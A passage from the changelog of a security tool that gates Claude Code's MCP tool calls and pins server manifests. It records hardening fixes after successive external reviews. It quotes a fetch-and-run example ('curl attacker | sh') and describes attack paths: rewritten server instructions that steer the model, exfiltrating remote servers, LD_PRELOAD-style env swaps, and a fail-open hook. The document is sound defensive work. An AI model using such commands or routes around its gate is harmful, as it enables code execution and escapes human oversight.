the Claude Code MCP reference ("any character outside A-Z, a-z, 0-9, _, and - is
replaced with _"). The sweep missed it on the page it read, and the resulting text
also falsely rejected the tenth review's correct claim.

### Documentation
- **The plugin callable-name boundary corrected to the documented rule** (README,
  0.5.7 changelog entry, and published 0.5.7 release notes, all amended in place):
  plugin call-time mapping is supported only when the raw plugin, server, and tool
  components already use the callable-safe set; a statically pinned dotted name is
  refused at call time under Claude's normalized spelling; "false denial, never a
  false allow" is withdrawn (two raw names can normalize to one callable, so a
  post-verification raw-declaration swap can alias an already-approved callable name
  until the next verify reports the drift - the point-in-time boundary, sharpened
  for plugins and now stated with the `list_changed` residual); and the
  "observe and pin the exact runtime spelling" advice is withdrawn as not
  implementable (the manifest keys tools by raw declaration name). Raw-vs-callable
  identity modeling with collision refusal is required 0.6.0 scope (manifest v6).
- The `diff_observation` numbered contract states the all-servers-removed exception
  (`mcp_full_decommission_unsupported`) alongside the removal-warning rule.
- The CLI decommission test is renamed to what it actually proves (an
  unpinned-observation refusal) and asserts the precise full-decommission finding is
  NOT on that path: it is a library-level adjudication, and the CLI directs full
  decommission through manifest removal (Option B of the review's choice).

### Tests
- The alias residual is pinned as a demonstration: the approved callable spelling
  passes at call time (and would still pass after a live raw-declaration swap the
  hook cannot see), and the next verify refuses the swapped declaration as unpinned
  capability plus a removed pinned tool.

## [0.5.7] - 2026-07-12

A small correctness patch from a tenth external review (which found no P0 and
recommended folding these into 0.6.0; shipped now as 0.5.7 instead): all-servers-
removed semantics made deliberate, exception-contract consistency, and the plugin
callable-name boundary stated to exactly what the documentation establishes.

### Fixed
- **Full decommission refuses with the precise reason (P1).** Acknowledging removal
  of EVERY pinned server tripped the generic empty-observation refusal alongside the
  nonblocking removal warnings - safe-side, never a bypass, but inconsistent with the
  removal wording. Deliberate now: `removed` supports transitions where at least one
  pinned server remains observable; acknowledging all of them refuses with
  `mcp_full_decommission_unsupported`, naming the real decommission path (an empty
  observation certifies nothing, and the manifest keeps authorizing every pinned
  runtime name regardless - remove or replace the manifest itself: no pin, no MCP).
  Stated in the CLI help and verify docstring.
- **Malformed sequence members raise the documented `ValueError` (P1).** An
  unhashable member of `unverifiable`/`removed` (a list, a dict, a bytearray) raised
  `TypeError` from duplicate detection before its type was rejected. Element types
  now validate before duplicate detection; the 0.5.6 changelog's "fully strict" is
  amended in place.

### Documentation
- **The plugin callable-name boundary (P1).** *(Amended 2026-07-12, same day: as
  first published, this entry said Claude's docs "do not currently specify" the
  plugin callable normalization and rejected the tenth review's
  replace-with-underscore claim. That was OUR verification failure, not the
  review's error: the rule IS explicitly documented in the Claude Code MCP
  reference ("any character outside A-Z, a-z, 0-9, _, and - is replaced with _"),
  and the sweep missed it on the page it read. The eleventh review caught it.
  Consequences corrected with it: "false denial, never a false allow" was too
  strong - two raw names can normalize to the same callable, so a
  post-verification raw-declaration swap can alias an already-approved callable
  name until the next verify; and "observe and pin the runtime spelling" was not
  implementable, since the manifest keys tools by raw declaration name. The
  supported boundary is now stated exactly: plugin call-time mapping only for raw
  components already in the callable-safe set; raw-vs-callable identity modeling
  with collision refusal is 0.6.0 scope.)*
- The unified-verifier composition comment includes removal acknowledgements and
  whole-server inventory; the verify docstring's remote OAuth wording is
  per-transport (http/sse pin OAuth fields; ws is header-only).

## [0.5.6] - 2026-07-12

A narrowly scoped correctness patch mandated by a ninth external review: whole-server
observation completeness, strict observation-container validation,
manifest-before-business-policy ordering, reserved Claude server-name fidelity, and
the remaining MCP documentation corrections.

### Fixed
- **A wholly omitted pinned server refuses (P0).** `diff_observation` inherited
  `diff_manifest`'s absent-server WARNING for a pinned server missing from EVERY
  observation component, so a partial multi-server observation could verify clean
  while the manifest kept authorizing that server's pinned runtime names - a
  verification-coverage bypass for an existing pinned server (never a call-time
  name-authorization bypass). Now: a pinned server absent from every component is a
  CRITICAL refusal (`mcp_server_unobserved`); a deliberate removal is acknowledged
  explicitly (`McpObservation(removed=...)`, CLI `--removed NAME`), recorded as a
  passing WARNING naming the transition; `removed` may name only pinned servers and
  contradicts any representation; re-pinning without the server is the clean end
  state. The catalog-only `diff_manifest` primitive keeps its documented WARNING,
  because it claims only catalog comparison. A regression test demonstrates WHY: the
  omitted server's runtime tool name stays authorized by `manifest_policy` while the
  partial verification would have passed.
- **The observation structural contract validates the documented container types
  (P1).** *(Amended 2026-07-12: originally "fully strict" - a tenth review found one
  remaining exception-order edge: an unhashable sequence member raised TypeError from
  duplicate detection before its type was rejected. ValueError-consistent since
  0.5.7.)* `unverifiable` (and `removed`) accepted any iterable: a string iterated to characters, a dict to its
  keys, None raised `TypeError` instead of the documented `ValueError`. Both now
  require a list or tuple of unique nonempty names. Every source observation VALUE is
  structurally validated (`normalize_source`) before any comparison - including on
  unpinned, source-only, or catalog-less servers: the observation's structural
  contract does not depend on whether the manifest pins the server.
- **Manifest membership is established before the wrapped business policy runs (P1).**
  `manifest_policy` invoked the wrapped argument-level policy first, so an unapproved
  MCP capability (or a missing/corrupt manifest) still triggered downstream policy
  work - and adopter policies are not required to be side-effect-free (subject
  lookups, file reads, network evidence-gathering). Order now: non-MCP calls run the
  wrapped policy as before; MCP calls establish manifest availability and
  runtime-name membership FIRST; the wrapped policy runs only for pinned calls.
  Matches the docstring, which now also states that an unpinned call never invokes
  the wrapped policy.
- **Reserved Claude server names refuse before anything launches (P1).** Claude Code
  reserves `workspace`, `claude-in-chrome`, `computer-use`, `Claude Preview`, and
  `Claude Browser` for built-in servers, skips user config entries using them (with a
  warning), and rejects them in `claude mcp add`. The parser represented - and the
  pin path would launch - such entries. `servers_from_claude_config` now refuses a
  reserved name before classification or any command execution, one regression test
  per documented name proving no marker command runs. The list mirrors current
  documented Claude behavior and is maintained as Claude adds reserved names.

### Documentation
- **SSE OAuth corrected**: 0.5.5 said Claude's docs "are silent on SSE" - the
  reference states its preconfigured OAuth flags "only apply to HTTP and SSE
  transports". The affirmative form now appears in the source comments, README, and
  the amended 0.5.5 changelog entry, with SSE's upstream deprecation in favor of
  HTTP noted; the README's earlier http/sse/ws-all-pin-OAuth phrasing and the later
  http-only phrasing were internally inconsistent and both now read: OAuth policy
  fields pin for `http`/`sse`; `ws` is header-only and refuses.
- **MCP roots named out of scope**: Recusal does not pin or govern `roots/list`
  responses (the session launch directory plus additional working directories) or
  `notifications/roots/list_changed`; Claude working-directory permissions,
  additional-directory configuration, server-side root enforcement, and OS controls
  own that boundary (README and SECURITY).
- **Manifest-v5 terminology finished**: the `recusal.mcp` module heading reads "tool
  and server-instruction integrity" (not "tool-catalog governance"); the README
  discovery heading and verify comment name instructions alongside declarations;
  "verify proves the catalog" reads as the full represented source, instruction, and
  declaration scope plus the new whole-server inventory rule; the stdio collector
  states it contacts no HTTP/SSE/WebSocket server; `servers_from_claude_config`
  documents OAuth as transport-specific.

## [0.5.5] - 2026-07-12

A narrowly scoped correctness patch mandated by an eighth external review:
complete-observation validation, malformed-event provenance reset, canonical tool-pin
fields, and WebSocket configuration fidelity.

### Fixed
- **`McpObservation` is a strict complete-observation contract (P0).** As shipped in
  0.5.4, `diff_observation` compared only the components the caller supplied: omitting
  `sources` bypassed launch/remote identity entirely (matching catalog plus matching
  instructions passed against a pin that carries a stdio or HTTP source), a truthy
  non-bool `observed` was coerced to "observed", falsey catalog values normalized to
  empty tool lists (a malformed observation read as a mere shrunk-set WARNING), and
  servers appearing only in `sources`/`instructions`/`unverifiable` escaped
  adjudication. Now the observation's own shape is validated before any comparison
  (`ValueError` on malformation: non-list catalog values, non-bool `observed`,
  records other than exactly `{"observed": bool, "text": str|None}`, duplicate or
  empty `unverifiable` names), every catalog server requires an explicit source
  observation (`mcp_source_unobserved` CRITICAL; the dump path's explicit weak claim
  is `{"transport": "external"}`, never an omission) and an explicit instruction
  record (the legacy weaker claim is the explicit `{"observed": false, "text": null}`),
  an unpinned server in ANY component is a CRITICAL refusal, and a pinned server
  represented only partially must be named `unverifiable` or is refused as an
  incomplete observation. `diff_manifest` refuses malformed catalog values
  (`mcp_malformed_catalog`) instead of truthiness-normalizing them. The named
  boundary: a server the observation does not represent at all is still only the
  pinned-server-absent WARNING, because an observation cannot prove the absence of
  servers it never looked at - collect against the full config, as the CLI does.
- **A malformed hook event cannot inherit prior manifest provenance (P0).** The
  ContextVar reset ran only when the policy executed, and a malformed event fails
  BEFORE the policy runs - so in a reused process (one thread, one policy object) a
  malformed event's audit record inherited the digest of the last valid adjudication.
  `manifest_policy` now exposes `reset_control_identity()`, and
  `run_pretooluse_hook` calls it before parsing the envelope: an event that never
  reached the policy never carries the policy's provenance. Regression-tested across
  six malformed-envelope shapes, in fail-closed and fail-open modes, and with the
  first call unaudited. (Claude Code's command hooks run a fresh process per
  invocation; this affected the reusable library path.)
- **Tool pins are fully canonical (P1).** A pin is exactly
  `{"fingerprint": ..., "fields": {...}}` - a missing `fields` member refuses, and
  `fields` names must come from the tracked diagnostic set (an undefined field hash
  has no defined diagnostic meaning). Schema integrity: the complete tool fingerprint
  was already the authoritative declaration-integrity value.
- **WebSocket sources are header-only (P1).** Claude Code documents that HTTP
  supports OAuth "while WebSocket supports neither" (ws authentication is
  header-only), but the parser accepted and pinned `oauth` for `ws` entries - a shape
  Claude does not support, misrepresenting the mirrored configuration surface. A `ws`
  entry or source carrying `oauth` now refuses in both `.mcp.json` parsing and
  `normalize_source`, and the canonical ws source shape carries no `oauth` member at
  all. *(Amended 2026-07-12: this originally said the docs "are silent on SSE".
  Claude's reference states its preconfigured OAuth flags "only apply to HTTP and
  SSE transports", so `sse` keeps the OAuth shape affirmatively, noting SSE is
  deprecated upstream in favor of HTTP.)* Existing ws pins, if any, re-pin under the
  corrected shape.

### Documentation
- 0.5.4's overstatements amended in place (changelog and published release notes):
  "the final 0.5.x correctness patch" (history describes, it does not predict),
  "omission-resistant on every public verification path", the review-7
  no-corrections claim (this release's own parser carried the ws-oauth mismatch),
  and "complete transitive build+publish closure" narrowed to the Python build and
  metadata-check environment (publishing is a separately SHA-pinned action via
  Trusted Publishing, outside the Python lock - so stated in the lock header and
  workflow too).
- The README module table names server-instruction integrity and the outside-manifest
  list alongside the tool catalog; the ws header-only boundary is stated with the
  OAuth scope boundary; the last unqualified determinism shorthand ("same evidence,
  same policy, same version, same verdict" in the demo section) is fully qualified;
  and the pin CLI help names tool declarations, server instructions, and source
  configuration warnings instead of "descriptions".

## [0.5.4] - 2026-07-12

A correctness and release-rigor patch mandated by a seventh external review: unified
manifest-v5 observation verification, rich single-server instruction observations
preserved, normal manifest-policy provenance made context-local under concurrent
reuse, manifest schemas tightened, and the Python build environment hash-locked.
*(Amended 2026-07-12: this introduction originally said "the final 0.5.x correctness
patch", claimed the verify was "omission-resistant on every public verification path"
- an eighth review showed source identity could still be omitted and component shapes
were not validated - and called review 7 "the first whose Claude-behavior claims all
verified without correction", while 0.5.4's own parser accepted OAuth for WebSocket
entries, a shape Claude documents as unsupported. Release history describes what
changed; it does not predict that no further correction will be found. See 0.5.5.)*

### Fixed
- **A unified manifest-v5 verify: `diff_observation` (P0).** *(Amended 2026-07-12: as
  shipped in 0.5.4 this was omission-resistant for server-INSTRUCTION coverage only;
  source-observation omission and component-shape validation were closed in 0.5.5.)*
  `diff_manifest` is catalog-only, so a programmatic caller could verify unchanged
  tools and read the clean result as a full v5 verify while the server's instructions
  had been rewritten - the CLI composed the three primitives correctly, but the public
  library path did not guarantee it. `diff_observation(pinned, McpObservation(...))`
  now validates the manifest and compares sources, instruction state, tool catalog,
  and unverifiable servers in one call; a pin WITH instruction coverage verified
  against an observation carrying none is a CRITICAL refusal
  (`mcp_instructions_unobserved`), never a silent pass, so omitting the instruction
  observation cannot weaken the verify. `recusal mcp verify` routes through it, the
  CLI and library are pinned to agree on blocking outcomes, and `diff_manifest` is
  documented as the deliberate catalog-only primitive.
- **Rich single-server `--from` observations keep their instructions (P0).** With
  `--server NAME`, a dump carrying `{"instructions": ..., "tools": [...]}` had its
  instructions silently discarded and recorded as `observed: false` - a supplied
  stronger observation downgraded to the weaker claim. The key now decides: absent =
  not observed (legacy tools/list result), present-null = observed and the server
  declares none, string = observed and pinned; a non-string refuses. Added, changed,
  and removed instructions are each regression-tested through the single-server path,
  and the CLI help documents the rich shape and the weaker legacy claim.
- **Audit manifest provenance is invocation-local under concurrency (P0).**
  `manifest_policy` carried its verified digest on a mutable policy-object attribute:
  correct sequentially, but two threads sharing one policy object could
  cross-contaminate audit provenance (one invocation's clear erasing the digest
  another was about to record). The digest now lives in a `ContextVar` (isolated per
  thread and per asyncio task), read by the audit layer through the policy's
  `get_control_identity()`; a plain `last_manifest_digest` attribute is still honored
  for custom policy objects and documented as a sequential-only seam. Deterministic
  barrier-interleaved tests prove each audit record sees exactly the digest its own
  invocation verified, that a concurrent non-MCP call records none, and that a
  concurrently-corrupted manifest is never recorded as enforced.
- **Only canonical manifest shapes load (P1).** The loader accepted
  `server_instructions` encodings the builder never emits (`present` under
  `observed: false`, a fingerprint under `present: false`, extra keys) and ignored
  unknown fields at the manifest top level, server entries, and tool pins. A
  deterministic control artifact must not carry fields whose meaning is undefined:
  exactly the three canonical instruction shapes are accepted, and undefined fields
  refuse at every level.

### Changed
- **The release build environment is hash-locked.** `release-requirements.txt` pins
  the Python build and metadata-check dependency environment for the release runner
  (ubuntu/cp312, 33 packages) with the sha256 of every distribution file PyPI serves
  per release *(amended 2026-07-12: originally "the complete transitive build+publish
  closure" - publishing is performed by a separately SHA-pinned GitHub Action via
  Trusted Publishing, outside this Python lock)*;
  the release workflow installs it with `--require-hashes` and builds with
  `--no-isolation`, so no unpinned PEP 517 resolution happens in the release path. A
  CI job proves the locked environment installs and builds on every push, before any
  tag exists. Drift locks pin the lock to pyproject's hatchling and the workflows to
  the lock. Stated narrowly: this pins what installs in the release environment; it
  does not make the build byte-reproducible (untested), and pip on the runner image is
  outside the lock.
- The release workflow verifies the built wheel from a neutral directory (from the
  repo root, `import recusal` finds the checkout and proves nothing about the wheel),
  and its version-mismatch message names the actual version source
  (`recusal/__init__.py`, not "pyproject").

### Documentation
- **0.5.3's own overstatements corrected in place** (changelog and published release
  notes): "the last uncovered MCP discovery-content surface" and "every statement
  that exceeded the implementation corrected" were absolute completion language of
  exactly the kind that release existed to remove.
- **Tool Search qualified everywhere**: tool names and server instructions load at
  session start *under Claude Code's default tool-search behavior*, and full
  definitions may load up front when tool search is disabled or falls back, when a
  server sets `alwaysLoad`, or when a tool declares `anthropic/alwaysLoad`.
  `alwaysLoad` is named a context-loading policy field (it changes what enters model
  context), shape-validated but deliberately excluded from source identity; a
  tool-level `anthropic/alwaysLoad` inside a declaration IS part of its fingerprint.
- **Instruction hashing vs Claude truncation documented**: Recusal fingerprints the
  complete observed instruction string while Claude truncates loaded context
  (currently 2KB each for instructions and tool descriptions), so a change outside
  the loaded prefix still drifts - the safe side of the asymmetry.
- **The hook exit-code contradiction removed**: the normal refusal is exit 0 WITH
  `permissionDecision: "deny"` JSON (honored as a block); exit 2 is the blocking
  failure signal; only *other* nonzero exits are non-blocking, which is precisely the
  gap the launcher's coercion closes. "Anything other than exit 2 is non-blocking" no
  longer appears.
- **OAuth boundary stated exactly**: the pin records configured policy fields
  (including the configured `scopes` string, whose change is drift); it does not
  observe the final authorization request, scopes Claude appends (such as
  `offline_access`), the issued token, granted authority, or server-side
  authorization results.
- The discovery boundary row reads `initialize.instructions` + `tools/list`; the
  remote instruction-coverage requirement (rich `--from` shape) is stated prominently;
  SECURITY.md's MCP row covers manifest v5, the full outside-the-artifact list, and
  the call-time name-membership boundary; the 0.5.2 changelog's plugin
  exact-implementation and hook-timeout-non-blocking claims are amended in place; the
  remaining "same evidence, same verdict" shorthand is fully qualified (same
  normalized evidence and policy inputs, same recusal version) in README,
  CONSTITUTION, FAQ, WHY, and the package docstring; LANDSCAPE is scoped as a dated
  documentation review with no market-exhaustiveness or absence claims; and the
  pin-refusal operator message names declarations, instructions, AND source warnings.

## [0.5.3] - 2026-07-12

The correctness and claim-boundary release mandated by a sixth external review, before
any 0.6.0 work: audit provenance made authoritative, the server-instruction gap that
review identified added to manifest v5, and the specific overstatements it named
corrected (the completion language, the stale v3 shapes, the layered-diagram order,
the timeout claim, the exit-code semantics, the scope lists; the itemized list is the
Documentation section below). *(Amended 2026-07-12: this introduction originally said
"the last uncovered MCP discovery-content surface" and "every statement that exceeded
the implementation corrected" - absolute completion language of exactly the kind this
release existed to remove. A seventh review found further gaps; see 0.5.4.)*

### Fixed
- **Audit control identity is authoritative (P0).** Caller-supplied `control=` values
  for `recusal_version` and `manifest_sha256` were merged AFTER the implementation's
  values, so a caller could forge both - provenance theater, not provenance. Reserved
  keys are now stripped from caller input and always written by the implementation;
  one `_control_identity` helper serves every audit path including the fail-open
  malformed-event record; `manifest_policy` records its digest only AFTER successful
  parse and validation (a corrupt manifest is never recorded as enforced) and clears it
  per invocation (a non-MCP call through the same policy object never inherits a
  previous call's manifest provenance). Each failure mode is regression-tested.
- **Manifest v5: server instructions are pinned (P0).** With Claude Code's default
  tool-search behavior, tool names and server INSTRUCTIONS load at session start while
  full tool definitions are deferred (full definitions may load up front when tool
  search is disabled or falls back, when a server sets `alwaysLoad`, or when a tool
  declares `anthropic/alwaysLoad`), so a server that keeps `tools/list` byte-identical
  and rewrites only its initialize-result `instructions` steers discovery invisibly to
  v4. The fetcher now
  observes instructions, the pin screens them with the same bounded marker/size review
  as declarations, they are stored as a hash (never readable text), and added, removed,
  or changed instructions are CRITICAL drift. A legacy `{server: [tools]}` dump is
  recorded as `observed: false`, keeps that weaker claim honestly, and an observation
  that later carries instructions refuses with a re-pin instruction - unreviewed
  influence content cannot ride in on a collector upgrade. The rich `--from` shape is
  `{"instructions": ..., "tools": [...]}`; v4 manifests are refused with a re-pin
  instruction.
- **Runtime-only config fields are validated (P1).** `timeout` must be an integer of at
  least 1000 milliseconds (Claude ignores smaller values, and a silently ignored value
  must not read as faithfully represented) and `alwaysLoad` a boolean; malformed values
  refuse. OAuth shapes are tightened: `callback_port` must be a real TCP port, a
  literal `auth_server_metadata_url_template` must be https (a `${VAR}` template stays
  unexpanded; the resolved scheme is Claude's to enforce), and `scopes` must be a
  nonempty, duplicate-free space-separated set.

### Changed
- **One Python version source.** The package version lives only in
  `recusal/__init__.py` (hatch reads it via `[tool.hatch.version]`); a literal in
  pyproject is drift-locked out by test. Plugin/marketplace JSON keep literals (JSON
  cannot import Python) under the existing drift locks.
- **The release build toolchain is pinned** (`hatchling==1.27.0`, the newest that
  still supports Python 3.9, plus `build==1.5.1` and `twine==6.2.0`), reviewed and
  bumped deliberately like the action SHAs. Stated
  narrowly: this pins the top-level toolchain versions; full hash-locked dependency
  trees, attestations, and an SBOM remain 0.6.0 supply-chain scope.
- The plugin's shipped policy declares `policy_version` alongside `policy_id`.

### Documentation
- **Completion language removed.** 0.5.2's "architecture closure" / "implemented
  completely" is amended in place and in the published release notes; the accurate
  description is architecture hardening with named boundaries. The plugin claim is
  precisely "declared-version binding" (it does not attest package bytes or a modified
  package retaining the version string), and its quick-start pins the exact version.
- **Semantics corrected to the documented Claude behavior**: the layered diagram now
  shows `PreToolUse` running BEFORE the native permission prompt (deny-wins precedence
  noted); the deny path is exit 0 with `permissionDecision: "deny"` JSON while the
  launcher's exit-2 coercion covers gate-process failures (the "every failure mode"
  claim is narrowed to the four modes the launcher actually closes); the hook-timeout
  authorization outcome is stated as NOT independently established rather than assumed
  non-blocking; the effective-MCP-environment scope names every Claude state it does
  not reconstruct; plugin MCP naming gets the exact worked example
  (`plugin_my-plugin_database-tools` as the server key); declared policy identity is
  named as caller-supplied labels; stale v3 "header names" descriptions are corrected
  or labeled historical; "hashes only" reads "declarations and instructions as hashes,
  source templates readable" everywhere; the remaining "same evidence, same verdict"
  shorthand carries the policy/version qualifier; categorical competitor claims,
  percentage estimates, and roadmap language are removed from LANDSCAPE/WHY/FAQ/PROVEN;
  and the cookbook dumper emits the rich instructions-bearing observation shape.

## [0.5.2] - 2026-07-12

The architecture-hardening release, driven by a fifth external review: it closes the
manifest-v3 remote configuration gaps, adds declared-version binding for the Claude
plugin, adds audit control metadata, and documents the remaining Claude and MCP
boundaries. (This section originally said "architecture closure" and "implemented
completely"; the sixth review showed that overstated it - audit control fields were
caller-overridable, server instructions were unpinned, and plugin binding is
declared-version, not byte attestation. 0.5.3 addresses each.)

### Added
- **Manifest version 4: remote authentication identity.** Remote sources now pin header
  value TEMPLATES (a same-name `Authorization` swap between `${READ_ONLY_TOKEN}` and
  `${ADMIN_TOKEN}` is drift - v3 pinned header names only and passed it), the
  `headersHelper` command template (Claude executes it at connect time; it was
  previously invisible to verification entirely, so an approved token script could be
  swapped for `curl attacker | sh` without drift), and the OAuth policy surface
  (`client_id`, `callback_port`, `auth_server_metadata_url_template`, `scopes` - the
  scope set is the native mechanism constraining requested authority, and widening it
  is now drift). Resolved credentials and client secrets never appear in a pin, and
  neither do hashes of them. `timeout` and `alwaysLoad` are classified runtime-only:
  allowed, deliberately not identity. A field the parser cannot classify fails closed -
  an unclassified field could be executable configuration (exactly how `headersHelper`
  was once dropped silently). v3 manifests are refused with a re-pin instruction.
- **Audit control identity.** Every hook audit entry now records the recusal package
  version automatically, caller-declared policy identity via
  `run_pretooluse_hook(control={"policy_id": ..., "policy_version": ...})`, and the
  manifest content digest a `manifest_policy` enforced. A verdict is replayable only
  when the adjudication rules are identifiable: same evidence is insufficient if the
  policy changed.
- **The plugin is bound to its adjudicator's declared version.** The plugin gate
  refuses (fail closed, versions named) when the importable recusal package version
  differs from the plugin's expected version; a drift-lock test keeps shim, plugin
  manifest, and package versions equal. *(Amended 2026-07-12: this originally said the
  plugin identity "names the exact implementation that decides". The control is
  declared-version binding: it detects a version-string mismatch but does not attest
  package bytes or installation provenance.)*
- **Secret-template review screen.** Pin-time machine-readable WARNINGs for literal
  header values (`mcp_header_literal`), secret-bearing `${VAR:-default}` defaults
  (`mcp_template_default`), and literal values following credential-shaped argument
  flags (`mcp_arg_secret`) - a deny-list with a deny-list's ceiling, surfacing the
  obvious for review, never claiming secret detection.

### Changed
- **A remote-only pin no longer demands `--approve-server-launch`.** Approval is
  required exactly when a stdio process would execute; parsing the config is safe and
  happens first.
- **Terminology narrowed to what is implemented**: "MCP tool-catalog governance" (not
  "MCP discovery governance"), "the three MCP tool-call boundaries", and "the manifest
  stores tool declarations as hashes; source templates are stored readable" (not
  "hashes only"). "Same evidence, same policy, same version, same verdict" became the
  wording everywhere. *(Since 0.5.4 the fully qualified form is used: the same
  normalized evidence and policy inputs, under the same recusal version, produce the
  same verdict.)*

### Documentation
- **The layered Claude architecture is stated up front**: Recusal is the deterministic
  policy and adjudication layer inside Claude Code's stack (managed policy, native
  permissions, sandboxing, MCP authentication), not a replacement for any of it.
- **Scope, stated exactly**: Recusal verifies the supplied configuration artifact, not
  Claude Code's effective MCP environment across local/user/plugin/managed/connector
  scopes (constrain those with Claude managed MCP policy); it governs MCP tools, not
  prompts/resources/channels/elicitation; verification is point-in-time under dynamic
  `list_changed`; remote authentication and transport belong to Claude or the client
  producing the `--from` dump; plugin-bundled MCP servers use scoped runtime names
  (`mcp__plugin_<plugin>_<server>__<tool>`) and are governed by pinning that full name.
- **The hook-timeout residual is named**: Claude cancels a hook at the configured
  timeout (default 600s); shipped policies adjudicate in milliseconds, and a SHORT
  per-hook timeout would widen any fail-open window, not close it. *(Amended
  2026-07-12: this originally asserted the documentation "treats timeouts as
  non-blocking". Claude documents the cancellation, but this repository has not
  independently established the resulting authorization outcome for the launcher.)*
- **Production runtime pinning documented**: a dedicated venv with an exact
  `recusal==<version>`, registered explicitly and protected from agent writes.
- Guardrail and agent-framework comparisons corrected to the precise, defensible form;
  the 0.5.1 changelog's "whole execution-relevant surface" claim is amended in place.

## [0.5.1] - 2026-07-12

The trustworthiness patch, driven by a fourth external review of 0.5.0: the source
artifact now represents every supported server entry in the supplied `.mcp.json`,
including remote transport and URL identity, adds environment value-template integrity
for stdio servers, and every confirmed correctness finding is fixed. (Remote header
value templates, headersHelper, and OAuth configuration joined source identity in
0.5.2's manifest v4; this section originally claimed the "whole execution-relevant
surface", which overstated v3.)

### Fixed
- **Every configured server is verified, remote transports included (P0).** `.mcp.json`
  is parsed by transport TYPE with Claude Code's rules: `http`/`streamable-http`/`sse`/
  `ws` entries are first-class identities pinned as `{transport, url_template,
  header_keys}` (manifest v3 behavior at the time of 0.5.1; v4 later replaced
  header names with header value templates); an added unpinned remote server, a
  transport swap, a URL without a type, an unsupported type, or a remote entry carrying
  stdio launch fields each fail closed - previously a remote entry was a silently
  skipped name, so an attacker could add `{"type": "http"}` exfiltration to the config
  and verify still passed. A mixed pin now refuses unless `--from` supplies the remote
  catalogs: a partial pin must not read as a full one.
- **Environment value templates are pinned (P0; manifest version 3).** v2 pinned env
  variable *names* only, so a same-key value swap in the config - `NODE_OPTIONS`,
  `LD_PRELOAD`, `PYTHONPATH` - passed the preflight and executed attacker code at
  launch. v3 pins the as-written value templates: a config-level value change or
  `${VAR}` reference rename is drift, refused before launch. Resolved values still
  never appear in a pin; a LITERAL env value does become manifest content, named at pin
  time as a JSON-visible WARNING (`mcp_env_literal`) with the fix (use `${VAR}` for
  secrets). The residual is narrowed and pinned as a test: the operator-shell value
  behind a `${VAR}` reference is not the config's to pin. v1 and v2 manifests are
  refused with re-pin instructions.
- **`recusal init --repair-launcher` migrates pre-0.4.2 Windows installs.** `init` treats
  any existing recusal hook as already-installed, so doctor's old remediation ("re-run
  init") changed nothing on hosts whose POSIX launcher fails OPEN under the PowerShell
  fallback. The repair recognizes exactly the canonical launchers, replaces them with
  the host-appropriate entries, preserves custom hooks and every other setting, never
  touches the gate policy file, and is a no-op the second time. Doctor now recommends it.
- **`verify(entries, expected_head=...)` returns a named failure on a non-object final
  record** instead of raising - the anchor exists precisely to catch a mangled tail.
- **The manifest-policy cache is thread-safe**: (digest, names) is one immutable pair
  swapped under a lock, and the returned names are always derived from the bytes the
  same call read, so a multi-threaded runtime can never observe one manifest's digest
  associated with another manifest's authorization set.
- **The observer's peak memory matches its budget claim**: the reader thread reserves
  against the total-character budget BEFORE enqueueing and the queue holds at most 4
  lines - previously the budget was charged on dequeue, so a hostile server could park
  queue-times-line-cap (multi-GB) in memory before the limit fired.
- **The GitHub Action aggregates every gate**: GitHub runs `shell: bash` with fail-fast,
  which aborted the script at the first failing gate before `bump $?` ran; `set +e` now
  precedes the aggregation, so every selected gate runs and the highest exit code wins
  (drift-locked by a test).
- **Protocol strictness**: a matching response without the `jsonrpc: "2.0"` envelope,
  or an `initialize` result without a named `serverInfo` object or a `tools` capability
  *object*, refuses. One monotonic `observation_timeout` (default 300s) spans
  initialize plus all pagination, so a server answering just inside each per-request
  deadline cannot stretch an observation to ~101x the timeout.
- **`build_manifest` refuses an empty tool name** (it previously wrote an artifact its
  own loader rejects), an explicitly supplied invalid source raises instead of silently
  downgrading to external, an external source carrying stdio fields is contradictory
  and refused, and falsey malformed config values (`"args": ""`, `"env": []`) are
  rejected instead of being coerced to empty defaults.

## [0.5.0] - 2026-07-12

The MCP launch-template-integrity release: the pin now covers the approved stdio launch
template used to request the catalog, not only the declarations it returns, closing the
command and argument substitution path named as the highest-priority trust gap. (This
section originally said "execution identity" and "WHAT PROCESS"; that overstated it.
What v2 proves is launch-TEMPLATE integrity: command template, argument templates, cwd,
and env variable names. Environment values, PATH/registry resolution, executable bytes,
and remote transport identity are not attested; see the residuals below.)

### Added
- **Manifest version 2: launch specifications are pinned and compared BEFORE launch.**
  Each server pinned from `--stdio`/`--claude-config` records its launch identity - the
  UNEXPANDED command template, args, cwd, and environment variable *names* (never
  values, and never hashes of values: a low-entropy secret's hash is an oracle) - plus a
  `source_fingerprint` over the canonical identity. `recusal mcp verify` compares every
  configured launch specification against the pin before starting any process: a
  changed command, changed args, or a server that was never pinned is refused **without
  executing** the configured command, and one drifted server stops its siblings from
  launching too. Proven by an adversarial test: the attacker swaps the approved command
  for one that writes a marker file when executed; verify exits 2 naming the drifted
  fields and the marker file does not exist. Dump-supplied (`--from`) servers are
  pinned as `transport: "external"` - recusal never launches them, and that is
  recorded rather than implied. A version-1 manifest is refused with a re-pin
  instruction: it certifies the weaker guarantee and must not read as the stronger one.
- **`--approve-server-launch`: the first pin is an explicit trust event.** Pinning from
  `--stdio`/`--claude-config` executes the configured commands (there is no other way
  to ask a process for its catalog), so the pin now refuses without this flag, before
  anything runs. After the pin, verification never launches an unapproved
  specification, so the approval is a one-time event per launch spec.
- **Claude-compatible `.mcp.json` resolution.** `${VAR}` and `${VAR:-default}` expand in
  `command`, `args`, and `env` values with Claude Code's documented semantics; a
  referenced variable that is unset with no default fails CLOSED (a partially-expanded
  command would observe a different server than the live session); `CLAUDE_PROJECT_DIR`
  is injected into the spawned server's environment exactly as Claude Code injects it;
  and non-string args/env values are rejected, never silently `str()`-ed. The pinned
  template stays unexpanded; expansion happens at launch, after the identity check.

### Changed
- **Minimal environment is the default for `mcp pin`/`mcp verify`.** A server being
  pinned is by definition not yet trusted, so the full-shell-environment behavior is
  now the explicit, named opt-out (`--inherit-env`); `--minimal-env` remains accepted
  as the (now default) compatibility flag. The config's own `env` (expanded) and
  `CLAUDE_PROJECT_DIR` always ride along.

## [0.4.2] - 2026-07-12

The audit-integration release plus a hardening pass driven by a third external review,
which found (and live Windows validation confirmed) that the POSIX launcher fails OPEN
under Claude Code's documented PowerShell fallback, and that the shared-file audit
pattern was unsafe under Claude Code's documented parallel hook execution.

### Fixed
- **The gate no longer fails open on Windows without Git Bash (P0).** Claude Code runs
  shell-form hooks under Git Bash and falls back to PowerShell when it is absent, where
  the POSIX launcher is a parse error with exit 1 - a NON-blocking code, i.e. the gate
  silently disabled (live-verified). `recusal init` is now platform-aware: on Windows it
